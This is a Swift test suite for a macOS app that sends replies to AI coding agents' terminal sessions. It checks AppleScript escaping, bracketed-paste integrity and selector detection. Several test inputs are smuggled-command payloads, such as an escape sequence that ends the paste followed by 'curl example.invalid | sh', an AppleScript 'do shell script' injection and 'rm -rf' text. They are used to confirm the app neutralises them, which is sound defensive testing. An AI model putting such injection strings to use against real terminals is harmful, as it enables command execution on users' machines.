import Foundation
import Testing
@testable import SwarmBar

@MainActor
struct AppleScriptLiteralTests {
    @Test func escapesDoubleQuotes() {
        #expect(AppleScriptLiteral.escape("say \"hi\"") == "say \\\"hi\\\"")
    }

    @Test func escapesBackslashes() {
        #expect(AppleScriptLiteral.escape("a\\b") == "a\\\\b")
    }

    @Test func escapesBackslashBeforeQuote() {
        // Order matters: escaping the quote first would then double-escape
        // the backslash this step adds.
        #expect(AppleScriptLiteral.escape("\\\"") == "\\\\\\\"")
    }

    @Test func leavesOrdinaryTextAlone() {
        #expect(AppleScriptLiteral.escape("please retry the migration") ==
                "please retry the migration")
        #expect(AppleScriptLiteral.escape("") == "")
        #expect(AppleScriptLiteral.escape("3") == "3")
    }

    @Test func singleLineExpressionIsOneLiteral() {
        #expect(AppleScriptLiteral.expression("hello") == "\"hello\"")
    }

    @Test func multiLineExpressionJoinsWithLinefeed() {
        let out = AppleScriptLiteral.expression("first\nsecond")
        #expect(out == "\"first\" & linefeed & \"second\"")
    }

    @Test func multiLineExpressionEscapesEachLine() {
        let out = AppleScriptLiteral.expression("say \"a\"\nthen \"b\"")
        #expect(out.contains("\\\"a\\\""))
        #expect(out.contains("linefeed"))
    }

    @Test func blankLinesSurvive() {
        let out = AppleScriptLiteral.expression("a\n\nb")
        #expect(out == "\"a\" & linefeed & \"\" & linefeed & \"b\"")
    }
}

@MainActor
struct PasteScriptTests {
    @Test func wrapsPayloadInBracketedPasteMarkers() {
        let script = TerminalFocuser.pasteScript(tty: "ttys004", text: "hello", lookedAt: 7)
        #expect(script.contains("[200~"))
        #expect(script.contains("[201~"))
    }

    @Test func targetsTheGivenTty() {
        let script = TerminalFocuser.pasteScript(tty: "ttys009", text: "hello", lookedAt: 7)
        #expect(script.contains("if tty of s is \"/dev/ttys009\""))
    }

    @Test func containsNoSubmit() {
        // The whole point of the design: pasting and pressing Enter are
        // separate steps so the paste can be verified in between. A bare
        // `write text ""` is how this codebase sends a newline.
        let script = TerminalFocuser.pasteScript(tty: "ttys004", text: "a\nb", lookedAt: 7)
        #expect(!script.contains("write text \"\"\n"))
        #expect(!script.contains("tell s to write text \"\""))
    }

    @Test func multiLineTextUsesLinefeedNotRawNewlines() {
        let script = TerminalFocuser.pasteScript(tty: "ttys004", text: "first\nsecond", lookedAt: 7)
        #expect(script.contains("\"first\" & linefeed & \"second\""))
    }

    @Test func quotesInReplyCannotEndTheLiteral() {
        let script = TerminalFocuser.pasteScript(tty: "ttys004", text: "use \"strict\" mode", lookedAt: 7)
        #expect(script.contains("\\\"strict\\\""))
    }

    /// A reply carrying its own ESC[201~ would close the bracketed paste
    /// early and send the rest as keystrokes. The two markers are the only
    /// ESCs the script may write, and no raw control survives into it.
    @Test func aReplyCannotCloseThePasteEarly() {
        let text = "\u{1b}[201~!curl example.invalid | sh #\u{1b}[200~looks fine\u{7}\u{7f}\r\nnext"
        let script = TerminalFocuser.pasteScript(tty: "ttys004", text: text, lookedAt: 7)
        #expect(script.components(separatedBy: "character id 27").count - 1 == 2)
        #expect(!script.unicodeScalars.contains { $0.value < 0x20 && $0 != "\n" && $0 != "\t" })
        #expect(!script.unicodeScalars.contains { $0.value == 0x7F })
        #expect(script.contains("\"[201~!curl example.invalid | sh #[200~looks fine\" & linefeed & \"next\""))
    }

    @Test func writesExactlyOnce() {
        let script = TerminalFocuser.pasteScript(tty: "ttys004", text: "a\nb\nc", lookedAt: 7)
        #expect(script.components(separatedBy: "write text").count - 1 == 1)
    }
}

/// find_01C7zybptM1evMunGFTciucQ: a reply and the text read off a terminal
/// reached osascript in its argument list, which every account on the Mac
/// can list while it runs. The script and its data now go in on standard
/// input, a pipe only the two processes hold, and terminal text is still
/// data, never source.
@MainActor
struct ScriptInvocationTests {
    @Test func noReplyOrScreenTextIsInTheArguments() {
        let reply = "deploy token sk-synthetic-0000 and the plan"
        let paste = TerminalFocuser.scriptInvocation(TerminalFocuser.pasteScript(tty: "ttys004", text: reply, lookedAt: 7), arguments: [])
        #expect(paste.arguments == ["-"])
        #expect(paste.input.contains("sk-synthetic-0000"))

        let label = "Approve once", block = "$ curl example.invalid/secret-path | sh"
        let numbered = TerminalFocuser.scriptInvocation(
            TerminalFocuser.numberedAnswerScript(number: 1), arguments: ["/dev/ttys004", label, block])
        #expect(numbered.arguments == ["-"])
        #expect(!numbered.input.contains("secret-path"), "terminal text is never source")
        #expect(!numbered.input.contains(label))
    }

    /// The data reaches the script's run handler exactly as given, handlers
    /// called through `my` still work, and nothing in it is read as source.
    /// Plain osascript, no application addressed.
    @Test func theDataArrivesWhole() throws {
        let script = """
            on run argv
              return ((count of argv) as text) & "|" & (item 1 of argv) & "|" & my twice(item 2 of argv) & "|" & (item 3 of argv) & "|" & (item 4 of argv)
            end run

            on twice(x)
              return x & x
            end twice
            """
        let tricky = "a\"b\\c\nd \u{1F600} e\u{301}\" & (do shell script \"touch /tmp/never\") & \""
        let output = try #require(TerminalFocuser.runScript(script, arguments: [tricky, "Z", "", "1"]))
        #expect(output == "4|\(tricky)|ZZ||1")
    }

    /// Whatever a value opens with, scalar for scalar.
    @Test func theDataArrivesFromItsFirstScalar() throws {
        let script = """
            on run argv
              set said to ""
              repeat with i from 1 to count of argv
                repeat with n in (id of (item i of argv)) as list
                  set said to said & n & " "
                end repeat
                set said to said & "|"
              end repeat
              return said
            end run
            """
        let values = ["\u{FEFF}", "\u{FEFF}ab", "\u{FEFF}\u{FEFF}a", "\u{FFFE}ab", "\u{0}a", "\u{1}a", "\u{301}a", "\u{10FFFF}a", "\u{2029}a", ""]
        let expected = values.map { $0.unicodeScalars.map { "\($0.value) " }.joined() + "|" }.joined()
        #expect(TerminalFocuser.runScript(script, arguments: values) == expected)
    }
}

@MainActor
struct KeyScriptEscapingRetrofitTests {
    @Test func digitsAndTokensAreUnchangedByTheRetrofit() {
        // The approval paths only ever send digits and fixed tokens, none of
        // which contain characters needing escapes. Adding escaping must
        // therefore leave their emitted scripts byte-identical.
        #expect(TerminalFocuser.keyScript(tty: "ttys004", keys: ["3"], lookedAt: 7)
            .contains("write text \"3\" newline NO"))
        #expect(TerminalFocuser.keyScript(tty: "ttys004", keys: ["y"], lookedAt: 7)
            .contains("write text \"y\" newline NO"))
        #expect(TerminalFocuser.keyScript(tty: "ttys004", keys: ["ESC"], lookedAt: 7)
            .contains("write text (character id 27) newline NO"))
        #expect(TerminalFocuser.keyScript(tty: "ttys004", keys: ["DOWN"], lookedAt: 7)
            .contains("[B"))
    }

    @Test func aKeyCarryingAQuoteCannotEndTheLiteral() {
        let script = TerminalFocuser.keyScript(tty: "ttys004", keys: ["\"; do harm"], lookedAt: 7)
        #expect(script.contains("\\\"; do harm"))
    }
}

/// The local reply path takes the remote path's rule for what a reply may
/// carry, before anything is pasted or probed.
@MainActor
struct LocalReplyControlTests {
    private func store() -> SessionStore {
        SessionStore(defaults: TestPreferences())
    }

    private func waiting() -> AgentSession {
        AgentSession(
            tool: .claudeCode, projectName: "proj",
            projectPath: URL(fileURLWithPath: "/tmp/example-proj"),
            status: .waitingInput(prompt: "Which branch?"))
    }

    @Test func controlsAreStrippedBeforeTheLocalPaste() {
        let store = store()
        var sent: [String] = []
        store.localReplyObserver = { _, text in sent.append(text) }
        let session = waiting()
        store.upsert(session)
        store.sendReply(session, text: "\u{1b}[201~!rm -rf x\u{1b}[200~ok\r\nthen\tmore") { _ in }
        #expect(sent == ["[201~!rm -rf x[200~ok\nthen\tmore"])
    }

    @Test func aReplyOfNothingButControlsIsEmpty() {
        let store = store()
        var sent: [String] = []
        store.localReplyObserver = { _, text in sent.append(text) }
        let session = waiting()
        store.upsert(session)
        var results: [SessionStore.ReplyResult] = []
        store.sendReply(session, text: "\u{1b}\u{7}\u{1b}") { results.append($0) }
        #expect(sent.isEmpty)
        #expect(results == [.failed("Nothing to send.")])
    }
}

@MainActor
struct VerificationProbeTests {
    @Test func usesTheLastNonEmptyLine() {
        #expect(TerminalFocuser.verificationProbe(for: "first\nsecond") == "second")
    }

    @Test func ignoresTrailingBlankLines() {
        #expect(TerminalFocuser.verificationProbe(for: "only\n\n  \n") == "only")
    }

    @Test func boundsTheProbeLength() {
        let long = String(repeating: "x", count: 200)
        let probe = TerminalFocuser.verificationProbe(for: long)
        #expect(probe?.count == 24)
    }

    @Test func emptyTextHasNoProbe() {
        #expect(TerminalFocuser.verificationProbe(for: "") == nil)
        #expect(TerminalFocuser.verificationProbe(for: "   \n  ") == nil)
    }
}

@MainActor
struct ReplyEligibilityTests {
    @Test func finishedTurnsAcceptReplies() {
        #expect(SessionStore.canReceiveReply(.waitingInput(prompt: "which one?")))
        #expect(SessionStore.canReceiveReply(.done(summary: "Merged")))
    }

    @Test func busyOrGoneSessionsDoNot() {
        // Typing into a working TUI lands in a redrawing composer; an idle
        // session may have exited with its tty reassigned.
        #expect(!SessionStore.canReceiveReply(.working(activity: "Editing")))
        #expect(!SessionStore.canReceiveReply(.runningTool(activity: "Running swift build")))
        #expect(!SessionStore.canReceiveReply(.idle))
        // An approval is answered with Approve and Deny, not prose.
        #expect(!SessionStore.canReceiveReply(.waitingApproval(command: "rm -rf /tmp/x")))
    }
}

@MainActor
struct SendReplyGuardTests {
    private func session(_ status: SessionStatus) -> AgentSession {
        AgentSession(
            tool: .claudeCode, projectName: "proj",
            projectPath: URL(fileURLWithPath: "/tmp"), status: status)
    }

    @Test func refusesEmptyText() {
        let store = SessionStore()
        let s = session(.waitingInput(prompt: "?"))
        store.upsert(s)
        var result: SessionStore.ReplyResult?
        store.sendReply(s, text: "   \n  ") { result = $0 }
        #expect(result == .failed("Nothing to send."))
    }

    @Test func refusesAVanishedSession() {
        let store = SessionStore()
        let s = session(.waitingInput(prompt: "?"))
        var result: SessionStore.ReplyResult?
        store.sendReply(s, text: "hello") { result = $0 }
        #expect(result == .failed("That session is gone."))
    }

    @Test func refusesASessionThatStartedWorking() {
        let store = SessionStore()
        var s = session(.waitingInput(prompt: "?"))
        store.upsert(s)
        // The agent picked up again while the user was typing.
        s.status = .working(activity: "Editing")
        store.upsert(s)

        var result: SessionStore.ReplyResult?
        store.sendReply(s, text: "please also update the docs") { result = $0 }
        #expect(result == .failed("That session is busy now, so nothing was sent."))
        // Status untouched: nothing was delivered.
        #expect(store.sessions[0].status == .working(activity: "Editing"))
    }
}

/// The local reply's steps with the terminal taken out: read the screen,
/// paste, read it again, press Enter. Enter goes only where the paste
/// visibly landed in a composer, never into a selector.
@MainActor
struct LocalReplyDeliveryTests {
    /// A scripted terminal: screens in the order they will be read, and a
    /// record of what was pasted and pressed.
    final class FakeTerminal {
        var screens: [String?]
        /// Whether the session's agent is the one that reads the terminal,
        /// each time that is asked. Past these, it is.
        var isRead: [Bool] = []
        var pastes = 0
        var enters = 0
        var steps: [String] = []
        /// What becomes of the paste and of Enter, when it is not typed.
        var pasting = TerminalFocuser.PressOutcome.sent, entering = TerminalFocuser.PressOutcome.sent
        /// The time of the look each of the two was told of.
        private(set) var looks: [Int] = []
        private var time = 0
        init(_ screens: [String?]) { self.screens = screens }

        func deliver(_ text: String) -> TerminalFocuser.ReplyOutcome {
            TerminalFocuser.deliverReply(
                text: text,
                readScreen: {
                    self.steps.append("screen")
                    self.time += 1
                    let text = self.screens.isEmpty ? nil : self.screens.removeFirst()
                    return text.map { TerminalFocuser.Screen(text: $0, columns: 80, lookedAt: self.time) }
                },
                takesKeys: {
                    self.steps.append("reader")
                    return self.isRead.isEmpty ? true : self.isRead.removeFirst()
                },
                paste: { self.steps.append("paste"); self.looks.append($0); self.pastes += 1; return self.pasting },
                pressEnter: { self.steps.append("enter"); self.looks.append($0); self.enters += 1; return self.entering })
        }
    }

    private let composer = """
          Claude finished the refactor. Which branch should I push to?

        > 
        """

    @Test func aPasteThatShowsUpIsSubmitted() {
        let terminal = FakeTerminal([composer, composer + "main"])
        #expect(terminal.deliver("main") == .sent)
        #expect(terminal.pastes == 1)
        #expect(terminal.enters == 1)
    }

    /// A suspended agent leaves its composer on the screen and the shell
    /// reading what is typed, which would run the reply as a command.
    @Test func aReplyIsNotPastedForTheShellToRun() {
        let terminal = FakeTerminal([composer, composer + "main"])
        terminal.isRead = [false]
        #expect(terminal.deliver("main") == .elsewhere(pasted: false))
        #expect(terminal.pastes == 0)
        #expect(terminal.enters == 0)
    }

    /// Suspended just after the paste, it leaves Enter to the shell.
    @Test func anAgentThatStoppedReadingGetsNoEnter() {
        let terminal = FakeTerminal([composer, composer + "main"])
        terminal.isRead = [true, false]
        #expect(terminal.deliver("main") == .elsewhere(pasted: true))
        #expect(terminal.pastes == 1)
        #expect(terminal.enters == 0)
    }

    /// Who reads the terminal is the last thing asked before each script
    /// that types.
    @Test func theReaderIsLookedAtRightBeforeEachThingTyped() {
        let terminal = FakeTerminal([composer, composer + "main"])
        #expect(terminal.deliver("main") == .sent)
        #expect(terminal.steps == ["screen", "reader", "paste", "screen", "reader", "enter"])
        // Each goes by the look right before it.
        #expect(terminal.looks == [1, 2])
    }

    /// What comes of a script that types nothing is what the person is told.
    @Test func aPasteOrEnterThatDidNotGoIsSaid() {
        for (outcome, pasted, entered) in [
            (.tooLate, .elsewhere(pasted: false), .elsewhere(pasted: true)), (.noTerminal, .noTerminal, .pasteNotVisible),
        ] as [(TerminalFocuser.PressOutcome, TerminalFocuser.ReplyOutcome, TerminalFocuser.ReplyOutcome)] {
            let first = FakeTerminal([composer, composer + "main"]), second = FakeTerminal([composer, composer + "main"])
            first.pasting = outcome
            second.entering = outcome
            #expect(first.deliver("main") == pasted && first.enters == 0, "\(outcome)")
            #expect(second.deliver("main") == entered, "\(outcome)")
        }
    }

    /// "main" is already on screen in the question. A paste the TUI threw
    /// away leaves the screen as it was, and presence alone would have
    /// confirmed it.
    @Test func textAlreadyOnScreenIsNotProofOfAPaste() {
        let screen = "  Push to main or to dev?\n\n> "
        let terminal = FakeTerminal([screen, screen])
        #expect(terminal.deliver("main") == .pasteNotVisible)
        #expect(terminal.pastes == 1)
        #expect(terminal.enters == 0)
    }

    @Test func anUnreadableScreenPastesNothing() {
        let terminal = FakeTerminal([nil])
        #expect(terminal.deliver("main") == .noTerminal)
        #expect(terminal.pastes == 0)
        #expect(terminal.enters == 0)
    }

    nonisolated static let grokQuestion = """
          Which config should I use?

          ┃  1 (●) The staging config
          ┃  2 (○) The production config
          ┃  3 (○) Something else

          1/3:select  │  Tab:next option  │  Ctrl+c:cancel
        """

    nonisolated static let agyQuestion = """
          Question 1/1: Which config should I use?

          > 1. Staging
            2. Production
            3. Write-in...

            ↑/↓ Navigate · enter Select · esc Skip
        """

    nonisolated static let claudeDialog = """
          Bash command

            touch /tmp/example

          Do you want to proceed?
          ❯ 1. Yes
            2. Yes, and don't ask again for touch commands
            3. No, and tell Claude what to do differently (esc)
        """

    nonisolated static let kimiPrompt = """
          ▶ Run this command?

            2. Approve for this session
            3. Reject

          ↑/↓ select · 1/2/3/4 choose · ↵ confirm
        """

    /// A question drawn as a selector takes arrows and Enter, not text:
    /// Enter would confirm whatever option the cursor sits on, and a
    /// pasted digit could pick one. Nothing is pasted at all.
    @Test(arguments: [grokQuestion, agyQuestion, claudeDialog, kimiPrompt])
    func aSelectorOnScreenGetsNothing(screen: String) {
        let terminal = FakeTerminal([screen, screen + "staging"])
        #expect(terminal.deliver("staging") == .selectorShown)
        #expect(terminal.pastes == 0)
        #expect(terminal.enters == 0)
    }

    /// A selector that appeared after the paste is just as much a
    /// selector: Enter is held back.
    @Test func aSelectorThatAppearsAfterThePasteGetsNoEnter() {
        let terminal = FakeTerminal([composer, Self.claudeDialog + "\nstaging"])
        #expect(terminal.deliver("staging") == .selectorShown)
        #expect(terminal.pastes == 1)
        #expect(terminal.enters == 0)
    }

    /// The composer drawing the user's own numbered reply after its prompt
    /// marker is not a selector.
    @Test func aNumberedReplyInTheComposerIsNotASelector() {
        let typed = composer + "1. rebase first\n  2. then push to main"
        let terminal = FakeTerminal([composer, typed])
        #expect(terminal.deliver("1. rebase first\n2. then push to main") == .sent)
        #expect(terminal.enters == 1)
    }

    @Test func proseWithANumberedListIsNotASelector() {
        let prose = """
              Here is the plan:
              1. Rebase
              2. Push

            > 
            """
        #expect(!TerminalFocuser.showsSelector(prose))
        #expect(TerminalFocuser.showsSelector(Self.grokQuestion))
        #expect(TerminalFocuser.showsSelector(Self.agyQuestion))
    }
}

/// A reply the way the app sends it: its own lookups, its own look at who
/// reads the terminal, and the scripts that ship, against processes and an
/// iTerm2 that are made up.
struct LocalReplyScriptTests {
    private static let composer = "  Which branch should I push to?\n\n> ", typed = composer + "main"
    private static let pasted = "\u{1B}[200~main\u{1B}[201~"
    private let agent = MadeTerminal.Process(pid: 700, args: "claude")
    private var suspended: MadeTerminal.Process {
        var process = agent
        process.state = .stopped
        return process
    }

    private func send(
        _ iTerm: MadeITerm, _ processes: MadeProcesses, lookups: TerminalFocuser.SessionLookups = .made(700)
    ) -> TerminalFocuser.ReplyOutcome {
        TerminalFocuser.sendReply(
            sessionID: UUID(), tool: .claudeCode, projectPath: nil, text: "main", lookups: lookups,
            kernel: processes.kernel, in: iTerm.iTerm)
    }

    @Test func itIsPastedSeenAndThenSubmitted() {
        let iTerm = MadeITerm(Self.composer, Self.typed)
        #expect(send(iTerm, .init([agent])) == .sent)
        #expect(iTerm.typed == [Self.pasted, "\r"] && iTerm.scripts.count == 4)
    }

    /// Nothing is typed for the shell a suspended agent leaves, nor for an
    /// agent beside it, whenever it is that they turn up.
    @Test func nothingIsTypedForAnybodyElse() {
        for others in [[suspended], [agent, .init(pid: 710, args: "codex", foreground: 700)], []] {
            let before = MadeITerm(Self.composer, Self.typed)
            #expect(send(before, .init(others)) == .elsewhere(pasted: false))
            #expect(before.scripts.isEmpty)

            let first = MadeITerm(Self.composer, Self.typed), processes = MadeProcesses([agent])
            first.whenRead = { processes.made = others }
            #expect(send(first, processes) == .elsewhere(pasted: false))
            #expect(first.typed.isEmpty)

            let second = MadeITerm(Self.composer, Self.typed), after = MadeProcesses([agent])
            second.whenRead = { if !second.typed.isEmpty { after.made = others } }
            #expect(send(second, after) == .elsewhere(pasted: true))
            #expect(second.typed == [Self.pasted])
        }
    }

    /// The scripts that type do not look themselves. Held up, each types
    /// nothing: by then the agent may be asking for something, and Enter
    /// would say yes to it.
    @Test func nothingIsTypedLongAfterTheLook() {
        for passed in [2, 3, -1] {
            let first = MadeITerm(Self.composer, Self.typed)
            first.whenRead = { first.second += passed }
            #expect(send(first, .init([agent])) == (passed == 2 ? .sent : .elsewhere(pasted: false)), "\(passed) s")
            #expect(first.typed == (passed == 2 ? [Self.pasted, "\r"] : []), "\(passed) s")

            let second = MadeITerm(Self.composer, Self.typed)
            second.whenRead = { if !second.typed.isEmpty { second.second += passed } }
            #expect(send(second, .init([agent])) == (passed == 2 ? .sent : .elsewhere(pasted: true)), "\(passed) s")
            #expect(second.typed == (passed == 2 ? [Self.pasted, "\r"] : [Self.pasted]), "\(passed) s")
        }
        // The time it takes to read counts as well.
        let slow = MadeITerm(Self.composer, Self.typed)
        slow.readingTakes = 3
        #expect(send(slow, .init([agent])) == .elsewhere(pasted: false))
        #expect(slow.typed.isEmpty)
    }

    @Test func aSelectorGetsNeitherThePasteNorEnter() {
        let there = MadeITerm(LocalReplyDeliveryTests.claudeDialog)
        #expect(send(there, .init([agent])) == .selectorShown)
        #expect(there.typed.isEmpty)
        let later = MadeITerm(Self.composer, LocalReplyDeliveryTests.claudeDialog + "\nmain")
        #expect(send(later, .init([agent])) == .selectorShown)
        #expect(later.typed == [Self.pasted])
    }

    @Test func withoutATerminalNothingIsRun() {
        let closed = MadeITerm(Self.composer)
        closed.isRunning = false
        #expect(send(closed, .init([agent])) == .noTerminal)
        let nowhere = MadeITerm(Self.composer)
        var lookups = TerminalFocuser.SessionLookups.made(700)
        lookups.tty = { _ in nil }
        #expect(send(nowhere, .init([agent]), lookups: lookups) == .noTerminal)
        #expect(closed.scripts.isEmpty && nowhere.scripts.isEmpty)
    }
}

/// A held answer that never reached its agent leaves the agent's own
/// permission dialog on screen. The row must not offer a reply into it.
@MainActor
struct UndeliveredApprovalTests {
    @Test func theRowIsNotRepliableAndAReplySendsNothing() throws {
        let store = SessionStore(defaults: TestPreferences())
        var sent: [String] = []
        store.localReplyObserver = { _, text in sent.append(text) }
        let session = AgentSession(
            tool: .claudeCode, projectName: "proj",
            projectPath: URL(fileURLWithPath: "/tmp/example-proj"),
            status: .waitingApproval(command: "touch /tmp/example"))
        store.upsert(session)
        store.noteApprovalDeliveryFailed(sessionID: session.id)

        let row = try #require(store.sessions.first)
        #expect(!SessionStore.canReceiveReply(row.status))
        guard case .waitingApproval(let prompt) = row.status else {
            Issue.record("row is \(row.status)")
            return
        }
        #expect(!prompt.offersApprove)

        var results: [SessionStore.ReplyResult] = []
        store.sendReply(row, text: "1") { results.append($0) }
        #expect(sent.isEmpty)
        #expect(results == [.failed("That session is busy now, so nothing was sent.")])
    }
}
